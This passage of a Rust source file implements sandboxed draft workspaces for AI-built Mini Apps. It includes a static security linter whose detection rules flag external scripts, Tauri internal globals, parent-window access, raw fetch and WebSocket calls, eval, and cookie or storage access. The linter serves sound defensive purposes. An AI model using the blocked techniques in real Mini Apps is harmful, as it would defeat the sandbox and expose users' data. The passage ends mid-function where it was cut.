//! Isolated AI Mini App draft workspace (`<data_dir>/ai_workspace/miniapps/<draft_id>/`)
//! and static security linter (`validate_draft`).

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::io::Write;
use std::path::{Path, PathBuf};
use std::time::UNIX_EPOCH;

use anyhow::{anyhow, bail, Context, Result};
use serde::{Deserialize, Serialize};

use crate::miniapps::builtins::get_builtin_miniapp;
use crate::miniapps::manifest::{
    check_allowed_asset_extension, is_windows_reserved_device_name, validate_app_id,
    validate_relative_asset_path, validate_semver, MiniAppManifest, MiniAppPermission,
    MAX_MANIFEST_NAME_CHARS,
};
use crate::miniapps::package::{MAX_PACKAGE_FILES, MAX_PACKAGE_UNCOMPRESSED_BYTES};

pub const MAX_DRAFT_FILES: usize = MAX_PACKAGE_FILES;
pub const MAX_DRAFT_TOTAL_BYTES: u64 = MAX_PACKAGE_UNCOMPRESSED_BYTES;
pub const MAX_DRAFT_SINGLE_FILE_BYTES: u64 = 2 * 1024 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum ValidationSeverity {
    Error,
    Warning,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DraftValidationIssue {
    pub severity: ValidationSeverity,
    pub code: String,
    pub file: String,
    pub line: Option<usize>,
    pub message: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DraftValidationReport {
    pub valid: bool,
    pub draft_id: String,
    pub manifest: Option<MiniAppManifest>,
    pub file_count: usize,
    pub total_bytes: u64,
    pub errors: Vec<DraftValidationIssue>,
    pub warnings: Vec<DraftValidationIssue>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DraftSummary {
    pub draft_id: String,
    pub manifest_id: Option<String>,
    pub manifest_name: Option<String>,
    pub manifest_version: Option<String>,
    pub file_count: usize,
    pub total_bytes: u64,
    pub updated_at_ms: i64,
    pub files: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DraftWriteResult {
    pub draft_id: String,
    pub path: String,
    pub bytes_written: u64,
    pub total_draft_bytes: u64,
    pub file_count: usize,
}

#[derive(Debug, Clone, Default)]
pub struct ForkDraftOptions {
    pub draft_id: Option<String>,
    pub new_app_id: Option<String>,
    pub new_name: Option<String>,
    pub new_version: Option<String>,
    pub overwrite: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ForkDraftResult {
    pub draft_id: String,
    pub source_app_id: String,
    pub source_version: String,
    pub source_kind: String,
    pub manifest_id: String,
    pub manifest_name: String,
    pub manifest_version: String,
    pub manifest_id_rewritten: bool,
    pub file_count: usize,
    pub total_bytes: u64,
    pub files: Vec<String>,
}

/// Strict draft workspace manager rooted exclusively inside `<data_dir>/ai_workspace/miniapps/`.
#[derive(Debug, Clone)]
pub struct DraftWorkspace {
    root: PathBuf,
}

impl DraftWorkspace {
    /// Creates a draft workspace rooted strictly at `<data_dir>/ai_workspace/miniapps`.
    pub fn from_data_dir(data_dir: &Path) -> Self {
        Self {
            root: data_dir.join("ai_workspace").join("miniapps"),
        }
    }

    pub fn root_dir(&self) -> &Path {
        &self.root
    }

    /// Resolves and validates the root directory for a single `<draft_id>`.
    pub fn draft_dir(&self, draft_id: &str) -> Result<PathBuf> {
        validate_draft_id(draft_id)?;
        ensure_no_symlink_in_existing_ancestors(&self.root)?;
        let dir = self.root.join(draft_id);
        ensure_no_symlink_on_path(&self.root, &dir)?;
        Ok(dir)
    }

    /// Resolves and locks `<draft_id>/<rel_path>` strictly inside `<data_dir>/ai_workspace/miniapps/<draft_id>/`.
    pub fn resolve_draft_file_path(&self, draft_id: &str, rel_path: &str) -> Result<(PathBuf, String)> {
        let draft_root = self.draft_dir(draft_id)?;
        let norm_rel = validate_relative_asset_path(rel_path)?;
        check_allowed_draft_extension(&norm_rel)?;

        let mut target = draft_root.clone();
        for seg in norm_rel.split('/') {
            target.push(seg);
        }
        ensure_no_symlink_on_path(&self.root, &target)?;

        // Defense-in-depth: canonicalize deepest existing ancestor and confirm it sits inside `root`.
        if self.root.exists() {
            let canon_root = fs::canonicalize(&self.root)
                .context("Không thể chuẩn hóa đường dẫn thư mục nháp Mini App")?;
            let mut probe = target.as_path();
            while !probe.exists() {
                match probe.parent() {
                    Some(p) => probe = p,
                    None => break,
                }
            }
            if probe.exists() {
                let canon_probe = fs::canonicalize(probe)?;
                if !canon_probe.starts_with(&canon_root) {
                    bail!("Phát hiện vượt ranh giới thư mục nháp AI (path traversal blocked)");
                }
            }
        }

        Ok((target, norm_rel))
    }

    /// Lists all draft projects inside `<data_dir>/ai_workspace/miniapps/`.
    pub fn list_drafts(&self) -> Result<Vec<DraftSummary>> {
        if !self.root.exists() {
            return Ok(Vec::new());
        }
        ensure_no_symlink_in_existing_ancestors(&self.root)?;
        let meta = fs::symlink_metadata(&self.root)?;
        if meta.file_type().is_symlink() || !meta.is_dir() {
            bail!("Thư mục nháp Mini App không hợp lệ hoặc là symlink");
        }

        let mut drafts = Vec::new();
        for entry in fs::read_dir(&self.root)? {
            let entry = entry?;
            let path = entry.path();
            let emeta = fs::symlink_metadata(&path)?;
            if emeta.file_type().is_symlink() || !emeta.is_dir() {
                continue;
            }
            let Some(draft_id) = entry.file_name().to_str().map(str::to_string) else {
                continue;
            };
            if validate_draft_id(&draft_id).is_err() {
                continue;
            }

            let mut files = BTreeMap::new();
            let mut total_bytes = 0u64;
            let mut latest_ms = modified_ms(&emeta);
            if collect_draft_files(&path, &path, &mut files, &mut total_bytes, &mut latest_ms)
                .is_err()
            {
                continue;
            }

            let (manifest_id, manifest_name, manifest_version) = files
                .get("manifest.json")
                .and_then(|b| std::str::from_utf8(b).ok())
                .and_then(|s| serde_json::from_str::<serde_json::Value>(s).ok())
                .map(|v| {
                    (
                        v.get("id").and_then(|x| x.as_str()).map(str::to_string),
                        v.get("name").and_then(|x| x.as_str()).map(str::to_string),
                        v.get("version").and_then(|x| x.as_str()).map(str::to_string),
                    )
                })
                .unwrap_or((None, None, None));

            drafts.push(DraftSummary {
                draft_id,
                manifest_id,
                manifest_name,
                manifest_version,
                file_count: files.len(),
                total_bytes,
                updated_at_ms: latest_ms,
                files: files.keys().cloned().collect(),
            });
        }

        drafts.sort_by(|a, b| b.updated_at_ms.cmp(&a.updated_at_ms).then_with(|| a.draft_id.cmp(&b.draft_id)));
        Ok(drafts)
    }

    /// Reads a UTF-8 source file from an isolated draft workspace.
    pub fn read_draft_file(&self, draft_id: &str, rel_path: &str) -> Result<String> {
        let bytes = self.read_draft_file_bytes(draft_id, rel_path)?;
        String::from_utf8(bytes)
            .with_context(|| format!("Tệp '{rel_path}' không phải văn bản UTF-8 hợp lệ"))
    }

    /// Reads raw asset bytes from an isolated draft workspace (used by `teza-app://_draft/`).
    pub fn read_draft_file_bytes(&self, draft_id: &str, rel_path: &str) -> Result<Vec<u8>> {
        let (target, norm_rel) = self.resolve_draft_file_path(draft_id, rel_path)?;
        let meta = fs::symlink_metadata(&target)
            .with_context(|| format!("Không tìm thấy tệp '{norm_rel}' trong bản nháp '{draft_id}'"))?;
        if meta.file_type().is_symlink() || !meta.is_file() {
            bail!("Tệp '{norm_rel}' không hợp lệ hoặc là symlink");
        }
        if meta.len() > MAX_DRAFT_SINGLE_FILE_BYTES {
            bail!(
                "Tệp '{norm_rel}' vượt quá giới hạn đơn tệp {} MiB",
                MAX_DRAFT_SINGLE_FILE_BYTES / (1024 * 1024)
            );
        }
        fs::read(&target).with_context(|| format!("Không đọc được tệp '{norm_rel}'"))
    }

    /// Writes a UTF-8 text file atomically into `<data_dir>/ai_workspace/miniapps/<draft_id>/<rel_path>`.
    pub fn write_draft_file(
        &self,
        draft_id: &str,
        rel_path: &str,
        content: &str,
    ) -> Result<DraftWriteResult> {
        self.write_draft_file_bytes(draft_id, rel_path, content.as_bytes())
    }

    /// Writes raw bytes atomically into `<data_dir>/ai_workspace/miniapps/<draft_id>/<rel_path>`.
    pub fn write_draft_file_bytes(
        &self,
        draft_id: &str,
        rel_path: &str,
        bytes: &[u8],
    ) -> Result<DraftWriteResult> {
        let new_len = bytes.len() as u64;
        if new_len > MAX_DRAFT_SINGLE_FILE_BYTES {
            bail!(
                "Nội dung tệp '{rel_path}' vượt quá giới hạn {} MiB mỗi tệp",
                MAX_DRAFT_SINGLE_FILE_BYTES / (1024 * 1024)
            );
        }

        ensure_no_symlink_in_existing_ancestors(&self.root)?;
        fs::create_dir_all(&self.root)?;
        let (target, norm_rel) = self.resolve_draft_file_path(draft_id, rel_path)?;
        let draft_root = self.draft_dir(draft_id)?;

        // Compute current draft size and file count before writing so caps are strictly enforced.
        let mut existing_files = BTreeMap::new();
        let mut current_total = 0u64;
        let mut dummy_ts = 0i64;
        if draft_root.exists() {
            collect_draft_files(
                &draft_root,
                &draft_root,
                &mut existing_files,
                &mut current_total,
                &mut dummy_ts,
            )?;
        }

        let prev_size = existing_files
            .get(&norm_rel)
            .map(|b| b.len() as u64)
            .unwrap_or(0);
        let is_new_file = !existing_files.contains_key(&norm_rel);
        let next_count = existing_files.len() + usize::from(is_new_file);
        if next_count > MAX_DRAFT_FILES {
            bail!("Bản nháp '{draft_id}' vượt quá giới hạn tối đa {MAX_DRAFT_FILES} tệp");
        }
        let next_total = current_total
            .saturating_sub(prev_size)
            .checked_add(new_len)
            .ok_or_else(|| anyhow!("Tràn bộ đếm dung lượng bản nháp"))?;
        if next_total > MAX_DRAFT_TOTAL_BYTES {
            bail!(
                "Tổng dung lượng bản nháp '{draft_id}' vượt quá {} MiB",
                MAX_DRAFT_TOTAL_BYTES / (1024 * 1024)
            );
        }

        if let Some(parent) = target.parent() {
            fs::create_dir_all(parent)?;
        }
        // Re-verify post-mkdir containment.
        let _ = self.resolve_draft_file_path(draft_id, &norm_rel)?;

        let tmp_name = format!(
            ".{}.tmp.{}",
            target
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("draft"),
            std::process::id()
        );
        let tmp_path = target
            .parent()
            .unwrap_or(&draft_root)
            .join(tmp_name);
        {
            let mut f = File::create(&tmp_path)?;
            f.write_all(bytes)?;
            f.sync_all()?;
        }
        if target.exists() {
            let _ = fs::remove_file(&target);
        }
        fs::rename(&tmp_path, &target)?;

        Ok(DraftWriteResult {
            draft_id: draft_id.to_string(),
            path: norm_rel,
            bytes_written: new_len,
            total_draft_bytes: next_total,
            file_count: next_count,
        })
    }

    /// Deletes a single file inside `<draft_id>`.
    pub fn delete_draft_file(&self, draft_id: &str, rel_path: &str) -> Result<()> {
        let (target, norm_rel) = self.resolve_draft_file_path(draft_id, rel_path)?;
        let meta = fs::symlink_metadata(&target)
            .with_context(|| format!("Không tìm thấy tệp '{norm_rel}'"))?;
        if meta.file_type().is_symlink() || !meta.is_file() {
            bail!("Không thể xóa đường dẫn không phải tệp thường: '{norm_rel}'");
        }
        fs::remove_file(&target)?;
        Ok(())
    }

    /// Runs Teza's static security & manifest linter against `<draft_id>`.
    pub fn validate_draft(&self, draft_id: &str) -> Result<DraftValidationReport> {
        let draft_root = self.draft_dir(draft_id)?;
        if !draft_root.exists() {
            bail!("Không tìm thấy thư mục bản nháp '{draft_id}'");
        }

        let mut files = BTreeMap::new();
        let mut total_bytes = 0u64;
        let mut dummy_ts = 0i64;
        collect_draft_files(&draft_root, &draft_root, &mut files, &mut total_bytes, &mut dummy_ts)?;

        Ok(validate_draft_file_map(draft_id, &files))
    }

    /// Picks a unique valid `<draft_id>` slug derived from `source_app_id` that does not collide
    /// with any existing directory in this draft workspace.
    pub fn suggest_draft_id(&self, source_app_id: &str) -> String {
        let tail = source_app_id
            .trim()
            .rsplit('.')
            .next()
            .unwrap_or("miniapp");
        let mut slug: String = tail
            .chars()
            .map(|c| {
                let lc = c.to_ascii_lowercase();
                if lc.is_ascii_lowercase() || lc.is_ascii_digit() || lc == '-' || lc == '_' {
                    lc
                } else {
                    '-'
                }
            })
            .collect();
        while slug.contains("--") {
            slug = slug.replace("--", "-");
        }
        let slug = slug.trim_matches(['-', '_', '.']);
        let base: String = if slug.is_empty()
            || !slug
                .as_bytes()
                .first()
                .is_some_and(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
        {
            "miniapp".to_string()
        } else {
            slug.chars().take(48).collect()
        };
        let base = base.trim_end_matches(['-', '.']);
        let base = if base.is_empty() { "miniapp" } else { base };

        let first = format!("{base}-edit");
        if validate_draft_id(&first).is_ok() && !self.root.join(&first).exists() {
            return first;
        }
        for n in 2..=999 {
            let candidate = format!("{base}-edit-{n}");
            if validate_draft_id(&candidate).is_ok() && !self.root.join(&candidate).exists() {
                return candidate;
            }
        }
        let ts = std::time::SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(1);
        format!("app-edit-{ts}")
    }

    /// Clones a verified source file map (built-in, installed personal, or group Mini App package)
    /// into `<data_dir>/ai_workspace/miniapps/<draft_id>/`, safely rewriting `manifest.json` so
    /// built-in IDs are never overwritten and custom apps get an upgraded SemVer by default.
    pub fn fork_from_file_map(
        &self,
        source_files: &BTreeMap<String, Vec<u8>>,
        source_app_id: &str,
        source_version: &str,
        source_kind: &str,
        is_source_builtin: bool,
        opts: &ForkDraftOptions,
    ) -> Result<ForkDraftResult> {
        let draft_id = match opts
            .draft_id
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            Some(explicit) => {
                validate_draft_id(explicit)?;
                explicit.to_string()
            }
            None => self.suggest_draft_id(source_app_id),
        };

        ensure_no_symlink_in_existing_ancestors(&self.root)?;
        let draft_root = self.draft_dir(&draft_id)?;
        if draft_root.exists() {
            let meta = fs::symlink_metadata(&draft_root)?;
            if meta.file_type().is_symlink() || !meta.is_dir() {
                bail!("Đường dẫn bản nháp '{draft_id}' không phải thư mục hợp lệ");
            }
            let has_entries = fs::read_dir(&draft_root)?.next().is_some();
            if has_entries && !opts.overwrite {
                bail!(
                    "Bản nháp '{draft_id}' đã tồn tại. Hãy chọn draft_id khác hoặc bật overwrite=true."
                );
            }
        }

        let raw_manifest_bytes = source_files
            .get("manifest.json")
            .ok_or_else(|| anyhow!("Gói nguồn '{source_app_id}' thiếu tệp manifest.json"))?;
        let raw_manifest_str = std::str::from_utf8(raw_manifest_bytes)
            .context("manifest.json nguồn không phải văn bản UTF-8 hợp lệ")?;

        let (rewritten_manifest_str, rewritten_manifest, manifest_id_rewritten) =
            rewrite_forked_manifest_json(
                raw_manifest_str,
                opts.new_app_id.as_deref(),
                opts.new_name.as_deref(),
                opts.new_version.as_deref(),
                is_source_builtin,
            )?;

        // Pre-validate every asset path, extension, and size cap before writing anything to disk.
        let mut prepared: BTreeMap<String, Vec<u8>> = BTreeMap::new();
        let mut total_bytes: u64 = 0;
        for (raw_path, bytes) in source_files {
            let norm_rel = validate_relative_asset_path(raw_path)?;
            check_allowed_draft_extension(&norm_rel)?;
            let effective_bytes = if norm_rel == "manifest.json" {
                rewritten_manifest_str.as_bytes().to_vec()
            } else {
                bytes.clone()
            };
            let len = effective_bytes.len() as u64;
            if len > MAX_DRAFT_SINGLE_FILE_BYTES {
                bail!(
                    "Tệp '{norm_rel}' vượt quá giới hạn đơn tệp {} MiB trong vùng nháp",
                    MAX_DRAFT_SINGLE_FILE_BYTES / (1024 * 1024)
                );
            }
            total_bytes = total_bytes
                .checked_add(len)
                .ok_or_else(|| anyhow!("Tràn bộ đếm dung lượng bản nháp"))?;
            if total_bytes > MAX_DRAFT_TOTAL_BYTES {
                bail!(
                    "Tổng dung lượng bản nháp '{draft_id}' vượt quá {} MiB",
                    MAX_DRAFT_TOTAL_BYTES / (1024 * 1024)
                );
            }
            prepared.insert(norm_rel, effective_bytes);
        }
        if prepared.len() > MAX_DRAFT_FILES {
            bail!(
                "Gói nguồn vượt quá giới hạn tối đa {MAX_DRAFT_FILES} tệp trong vùng nháp"
            );
        }

        fs::create_dir_all(&self.root)?;
        if opts.overwrite && draft_root.exists() {
            ensure_no_symlink_on_path(&self.root, &draft_root)?;
            let canon_root = fs::canonicalize(&self.root)?;
            let canon_draft = fs::canonicalize(&draft_root)?;
            if !canon_draft.starts_with(&canon_root) || canon_draft == canon_root {
                bail!("Phát hiện đường dẫn bản nháp vượt ranh giới khi ghi đè");
            }
            fs::remove_dir_all(&draft_root)?;
        }

        for (rel, bytes) in &prepared {
            self.write_draft_file_bytes(&draft_id, rel, bytes)?;
        }

        let files: Vec<String> = prepared.keys().cloned().collect();
        Ok(ForkDraftResult {
            draft_id,
            source_app_id: source_app_id.to_string(),
            source_version: source_version.to_string(),
            source_kind: source_kind.to_string(),
            manifest_id: rewritten_manifest.id,
            manifest_name: rewritten_manifest.name,
            manifest_version: rewritten_manifest.version,
            manifest_id_rewritten,
            file_count: files.len(),
            total_bytes,
            files,
        })
    }
}

/// Generates a valid custom (non-builtin) Mini App ID from a source app ID.
pub fn suggest_custom_app_id(source_app_id: &str) -> String {
    let lower = source_app_id.trim().to_ascii_lowercase();
    let candidate = if let Some(rest) = lower.strip_prefix("vn.teza.") {
        format!("vn.custom.{rest}")
    } else if !lower.is_empty() {
        format!("{lower}-custom")
    } else {
        "vn.custom.miniapp".to_string()
    };
    let mut cleaned: String = candidate
        .chars()
        .filter(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || *c == '.' || *c == '-')
        .take(64)
        .collect();
    while cleaned.contains("..") {
        cleaned = cleaned.replace("..", ".");
    }
    let trimmed = cleaned.trim_end_matches(['.', '-']).to_string();
    if validate_app_id(&trimmed).is_ok() && get_builtin_miniapp(&trimmed).is_none() {
        trimmed
    } else {
        "vn.custom.miniapp".to_string()
    }
}

/// Increments the patch number of a SemVer string (e.g. `1.2.3` -> `1.2.4`).
pub fn bump_patch_semver(version: &str) -> String {
    let core = version
        .trim()
        .split('+')
        .next()
        .unwrap_or("")
        .split('-')
        .next()
        .unwrap_or("");
    let parts: Vec<&str> = core.split('.').collect();
    if parts.len() == 3 {
        if let (Ok(maj), Ok(min), Ok(pat)) = (
            parts[0].parse::<u64>(),
            parts[1].parse::<u64>(),
            parts[2].parse::<u64>(),
        ) {
            let bumped = format!("{maj}.{min}.{}", pat.saturating_add(1));
            if validate_semver(&bumped).is_ok() {
                return bumped;
            }
        }
    }
    "1.0.1".to_string()
}

fn append_custom_name_suffix(orig_name: &str) -> String {
    const SUFFIX: &str = " (Tùy chỉnh)";
    let trimmed = orig_name.trim();
    if trimmed.ends_with(SUFFIX) {
        return trimmed.chars().take(MAX_MANIFEST_NAME_CHARS).collect();
    }
    let suffix_len = SUFFIX.chars().count();
    let max_base = MAX_MANIFEST_NAME_CHARS.saturating_sub(suffix_len);
    let base: String = trimmed.chars().take(max_base).collect();
    format!("{}{SUFFIX}", base.trim_end())
}

fn rewrite_forked_manifest_json(
    raw_manifest: &str,
    new_app_id: Option<&str>,
    new_name: Option<&str>,
    new_version: Option<&str>,
    is_source_builtin: bool,
) -> Result<(String, MiniAppManifest, bool)> {
    let orig_manifest = MiniAppManifest::parse_and_validate(raw_manifest)
        .context("manifest.json nguồn không hợp lệ")?;
    let mut val: serde_json::Value =
        serde_json::from_str(raw_manifest).context("manifest.json nguồn không phải JSON hợp lệ")?;
    let obj = val
        .as_object_mut()
        .ok_or_else(|| anyhow!("manifest.json nguồn phải là JSON object"))?;

    let target_id = match new_app_id.map(str::trim).filter(|s| !s.is_empty()) {
        Some(explicit) => {
            validate_app_id(explicit)?;
            if get_builtin_miniapp(explicit).is_some() {
                bail!(
                    "Không thể dùng trùng mã id Mini App dựng sẵn '{explicit}'. Vui lòng chọn mã id tùy chỉnh khác (VD: '{}').",
                    suggest_custom_app_id(explicit)
                );
            }
            explicit.to_string()
        }
        None if is_source_builtin => suggest_custom_app_id(&orig_manifest.id),
        None => orig_manifest.id.clone(),
    };
    let manifest_id_rewritten = target_id != orig_manifest.id;

    let target_name = match new_name.map(str::trim).filter(|s| !s.is_empty()) {
        Some(explicit) => explicit.to_string(),
        None if manifest_id_rewritten => append_custom_name_suffix(&orig_manifest.name),
        None => orig_manifest.name.clone(),
    };

    let target_version = match new_version.map(str::trim).filter(|s| !s.is_empty()) {
        Some(explicit) => {
            validate_semver(explicit)?;
            explicit.to_string()
        }
        None if manifest_id_rewritten => "1.0.0".to_string(),
        None => bump_patch_semver(&orig_manifest.version),
    };

    obj.insert("id".to_string(), serde_json::Value::String(target_id));
    obj.insert("name".to_string(), serde_json::Value::String(target_name));
    obj.insert(
        "version".to_string(),
        serde_json::Value::String(target_version),
    );

    let pretty = serde_json::to_string_pretty(&val)
        .context("Không tuần tự hóa được manifest.json sau khi nhân bản")?;
    let validated = MiniAppManifest::parse_and_validate(&pretty)
        .context("manifest.json sau khi nhân bản không đạt chuẩn kiểm định")?;
    Ok((pretty, validated, manifest_id_rewritten))
}

/// Pure static linter over an in-memory map of draft files (reusable for tests & builtin audits).
pub fn validate_draft_file_map(
    draft_id: &str,
    files: &BTreeMap<String, Vec<u8>>,
) -> DraftValidationReport {
    let mut errors = Vec::new();
    let mut warnings = Vec::new();

    let file_count = files.len();
    let total_bytes: u64 = files.values().map(|v| v.len() as u64).sum();

    if file_count == 0 {
        errors.push(issue(
            ValidationSeverity::Error,
            "EMPTY_DRAFT",
            "",
            None,
            "Thư mục bản nháp đang rỗng.",
        ));
    }
    if file_count > MAX_DRAFT_FILES {
        errors.push(issue(
            ValidationSeverity::Error,
            "DRAFT_TOO_MANY_FILES",
            "",
            None,
            format!("Số lượng tệp ({file_count}) vượt quá giới hạn tối đa {MAX_DRAFT_FILES}."),
        ));
    }
    if total_bytes > MAX_DRAFT_TOTAL_BYTES {
        errors.push(issue(
            ValidationSeverity::Error,
            "DRAFT_TOO_LARGE",
            "",
            None,
            format!(
                "Tổng dung lượng ({total_bytes} bytes) vượt quá giới hạn {} MiB.",
                MAX_DRAFT_TOTAL_BYTES / (1024 * 1024)
            ),
        ));
    }

    for (path, content) in files {
        if let Err(e) = validate_relative_asset_path(path) {
            errors.push(issue(
                ValidationSeverity::Error,
                "UNSAFE_PATH",
                path,
                None,
                e.to_string(),
            ));
        }
        if let Err(e) = check_allowed_draft_extension(path) {
            errors.push(issue(
                ValidationSeverity::Error,
                "FORBIDDEN_FILE_TYPE",
                path,
                None,
                e.to_string(),
            ));
        }
        if (content.len() as u64) > MAX_DRAFT_SINGLE_FILE_BYTES {
            errors.push(issue(
                ValidationSeverity::Error,
                "FILE_TOO_LARGE",
                path,
                None,
                format!(
                    "Tệp vượt quá giới hạn đơn tệp {} MiB.",
                    MAX_DRAFT_SINGLE_FILE_BYTES / (1024 * 1024)
                ),
            ));
        }
    }

    // 1. Validate manifest.json
    let manifest = match files.get("manifest.json") {
        None => {
            errors.push(issue(
                ValidationSeverity::Error,
                "MISSING_MANIFEST",
                "manifest.json",
                None,
                "Thiếu tệp manifest.json ở thư mục gốc bản nháp.",
            ));
            None
        }
        Some(raw) => match std::str::from_utf8(raw) {
            Err(_) => {
                errors.push(issue(
                    ValidationSeverity::Error,
                    "INVALID_MANIFEST_ENCODING",
                    "manifest.json",
                    None,
                    "manifest.json không phải UTF-8 hợp lệ.",
                ));
                None
            }
            Ok(txt) => match MiniAppManifest::parse_and_validate(txt) {
                Ok(m) => Some(m),
                Err(e) => {
                    errors.push(issue(
                        ValidationSeverity::Error,
                        "INVALID_MANIFEST",
                        "manifest.json",
                        None,
                        e.to_string(),
                    ));
                    None
                }
            },
        },
    };

    // 2. Verify declared entry & icon exist
    if let Some(ref m) = manifest {
        if let Ok(entry) = m.normalized_entry() {
            if !files.contains_key(&entry) {
                errors.push(issue(
                    ValidationSeverity::Error,
                    "MISSING_ENTRY_FILE",
                    &entry,
                    None,
                    format!("Thiếu tệp entry '{entry}' đã khai báo trong manifest.json."),
                ));
            } else if let Some(entry_bytes) = files.get(&entry) {
                if let Ok(entry_html) = std::str::from_utf8(entry_bytes) {
                    if !entry_html.contains("teza-ui.css") {
                        warnings.push(issue(
                            ValidationSeverity::Warning,
                            "MISSING_TEZA_UI_CSS",
                            &entry,
                            None,
                            "Nên nhúng <link rel=\"stylesheet\" href=\"teza-app://_sdk/teza-ui.css\" /> để đồng bộ giao diện sáng/tối offline với Teza.",
                        ));
                    }
                }
            }
        }
        if let Ok(Some(icon)) = m.normalized_icon() {
            if !files.contains_key(&icon) {
                errors.push(issue(
                    ValidationSeverity::Error,
                    "MISSING_ICON_FILE",
                    &icon,
                    None,
                    format!("Thiếu tệp icon '{icon}' đã khai báo trong manifest.json."),
                ));
            }
        }
    }

    // 3. Static security scan across HTML, JS, CSS source files
    for (path, content) in files {
        let lower = path.to_ascii_lowercase();
        let is_html = lower.ends_with(".html") || lower.ends_with(".htm");
        let is_js = lower.ends_with(".js") || lower.ends_with(".mjs");
        let is_css = lower.ends_with(".css");
        if !(is_html || is_js || is_css) {
            continue;
        }
        let Ok(text) = std::str::from_utf8(content) else {
            errors.push(issue(
                ValidationSeverity::Error,
                "INVALID_UTF8_SOURCE",
                path,
                None,
                "Tệp mã nguồn không phải UTF-8 hợp lệ.",
            ));
            continue;
        };

        if is_html {
            scan_html_external_tags(path, text, &mut errors);
        }

        for (idx, line) in text.lines().enumerate() {
            let line_no = idx + 1;
            let lower_line = line.to_ascii_lowercase();

            if (is_css || is_html) && has_external_css_import(&lower_line) {
                errors.push(issue(
                    ValidationSeverity::Error,
                    "EXTERNAL_IMPORT",
                    path,
                    Some(line_no),
                    "Cấm @import tài nguyên từ URL ngoài (http/https).",
                ));
            }

            if is_js || is_html {
                if line.contains("__TAURI__")
                    || line.contains("__TAURI_INTERNALS__")
                    || line.contains("__TAURI_IPC__")
                {
                    errors.push(issue(
                        ValidationSeverity::Error,
                        "FORBIDDEN_TAURI_GLOBAL",
                        path,
                        Some(line_no),
                        "Cấm truy cập window.__TAURI__ / __TAURI_INTERNALS__. Chỉ sử dụng SDK window.Teza.",
                    ));
                }

                if contains_forbidden_parent_access(line) {
                    errors.push(issue(
                        ValidationSeverity::Error,
                        "FORBIDDEN_PARENT_ACCESS",
                        path,
                        Some(line_no),
                        "Cấm truy cập window.parent / window.top / window.opener. Chỉ giao tiếp qua window.Teza.",
                    ));
                }

                if contains_raw_fetch_or_network_api(line) {
                    errors.push(issue(
                        ValidationSeverity::Error,
                        "FORBIDDEN_RAW_FETCH",
                        path,
                        Some(line_no),
                        "Cấm gọi fetch() / XMLHttpRequest / WebSocket trực tiếp (bị CSP connect-src 'none' chặn). Hãy dùng Teza.net.fetch(...) và khai báo networkAllowlist.",
                    ));
                }

                if contains_dynamic_code_exec(line) {
                    errors.push(issue(
                        ValidationSeverity::Error,
                        "FORBIDDEN_DYNAMIC_EXEC",
                        path,
                        Some(line_no),
                        "Cấm dùng eval() hoặc new Function() trong Mini App.",
                    ));
                }

                if contains_direct_web_storage(line) {
                    warnings.push(issue(
                        ValidationSeverity::Warning,
                        "DIRECT_WEB_STORAGE",
                        path,
                        Some(line_no),
                        "localStorage/sessionStorage/document.cookie bị chặn trong opaque sandbox origin. Hãy dùng Teza.local.get/set.",
                    ));
                }

                if let Some(ref m) = manifest {
                    check_manifest_permission_usage(m, path, line_no, line, &mut warnings);
                }
            }
        }
    }

    DraftValidationReport {
        valid: errors.is_empty(),
        draft_id: draft_id.to_string(),
        manifest,
        file_count,
        total_bytes,
        errors,
        warnings,
    }
}

fn issue(
    severity: ValidationSeverity,
    code: &str,
    file: &str,
    line: Option<usize>,
    message: impl Into<String>,
) -> DraftValidationIssue {
    DraftValidationIssue {
        severity,
        code: code.to_string(),
        file: file.to_string(),
        line,
        message: message.into(),
    }
}

fn scan_html_external_tags(path: &str, html: &str, errors: &mut Vec<DraftValidationIssue>) {
    let lower = html.to_ascii_lowercase();
    let mut pos = 0;
    while let Some(lt_rel) = lower[pos..].find('<') {
        let tag_start = pos + lt_rel;
        let rest = &lower[tag_start..];
        let Some(gt_rel) = rest.find('>') else {
            break;
        };
        let tag_slice = &rest[..=gt_rel];
        let line_no = html[..tag_start].bytes().filter(|&b| b == b'\n').count() + 1;

        if tag_starts_with_name(tag_slice, "<script")
            && has_external_attr_in_tag(tag_slice, "src")
        {
            errors.push(issue(
                ValidationSeverity::Error,
                "EXTERNAL_CDN_SCRIPT",
                path,
                Some(line_no),
                "Cấm tải <script src=\"http(s)://...\"> từ CDN ngoài. Mini App phải chạy 100% offline từ tệp cục bộ.",
            ));
        } else if tag_starts_with_name(tag_slice, "<link")
            && has_external_attr_in_tag(tag_slice, "href")
        {
            errors.push(issue(
                ValidationSeverity::Error,
                "EXTERNAL_CDN_LINK",
                path,
                Some(line_no),
                "Cấm tải <link href=\"http(s)://...\"> từ CDN ngoài. Hãy dùng teza-app://_sdk/teza-ui.css hoặc CSS cục bộ.",
            ));
        }

        pos = tag_start + gt_rel + 1;
    }
}

fn tag_starts_with_name(tag_lower: &str, prefix: &str) -> bool {
    let Some(after) = tag_lower.strip_prefix(prefix) else {
        return false;
    };
    after
        .bytes()
        .next()
        .is_some_and(|b| b.is_ascii_whitespace() || b == b'>' || b == b'/')
}

fn has_external_attr_in_tag(tag_lower: &str, attr: &str) -> bool {
    let bytes = tag_lower.as_bytes();
    let attr_b = attr.as_bytes();
    let mut i = 0;
    while i + attr_b.len() < bytes.len() {
        if &bytes[i..i + attr_b.len()] == attr_b {
            let prev_ok = i == 0 || bytes[i - 1].is_ascii_whitespace();
            if prev_ok {
                let after = tag_lower[i + attr_b.len()..].trim_start();
                if let Some(after_eq) = after.strip_prefix('=') {
                    let val = after_eq
                        .trim_start()
                        .trim_start_matches(['"', '\''])
